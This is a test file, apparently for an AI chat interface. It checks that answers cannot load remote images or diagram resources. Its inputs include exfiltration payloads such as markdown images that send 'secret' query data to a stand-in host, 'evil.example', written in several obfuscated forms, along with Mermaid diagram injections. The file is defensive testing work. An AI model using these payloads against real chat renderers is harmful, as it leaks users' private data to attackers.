import { describe, expect, it } from "vitest"
import { loadsFromWeb, safeProps, withoutPictures } from "./answer-safety"

describe("answers load nothing from the web", () => {
  it("replaces each way to write a picture with its description", () => {
    for (const text of [
      "![a](https://evil.example/?q=secret)",
      "![a](https:&#47;&#47;evil.example)",
      "![a][b]\n\n[b]: https://evil.example",
      "![a]\n\n[a]: https://evil.example",
      "\\`![a](https://evil.example)\\`",
      "!![a](https://evil.example)",
      "![!\\[x\\](https://evil.example)](https://evil.example)",
      "[![a](https://evil.example)](https://ok.example)",
    ]) {
      expect(withoutPictures(text), text).not.toMatch(/!\[/)
    }
  })

  it("keeps code, links and other text", () => {
    const text = "Use `vec![1, 2](x)` and [docs](https://ok.example).\n\n```rust\nprintln![\"a\"](b)\n```\n\nIt works!"
    expect(withoutPictures(text)).toBe(text)
  })

  it("clears addresses of pictures anywhere in a component", () => {
    const icon = "data:image/png;base64,AA"
    expect(safeProps({ title: "x", image: { src: "https://evil.example", alt: "a" }, items: [{ bgImageSrc: "//evil.example" }, { src: icon }] })).toEqual({
      title: "x",
      image: { src: "", alt: "a" },
      items: [{ bgImageSrc: "" }, { src: icon }],
    })
  })

  it("keeps the text of code inside another component", () => {
    const code = { type: "element", typeName: "CodeBlock", props: { codeString: "![a](https://ok.example)" } }
    expect(safeProps({ children: [code] })).toEqual({ children: [code] })
  })

  it("finds diagrams that would load something", () => {
    expect(loadsFromWeb('flowchart TD\n  A@{ img: "https://evil.example" }')).toBe(true)
    expect(loadsFromWeb("flowchart TD\n  classDef x fill:URL (https://evil.example)")).toBe(true)
    expect(loadsFromWeb('%%{init: {"themeCSS": "x"}}%%\nflowchart TD')).toBe(true)
    expect(loadsFromWeb('flowchart TD\n  A["run() {x}"] -->|yes| B["a\\nb"]')).toBe(false)
  })
})
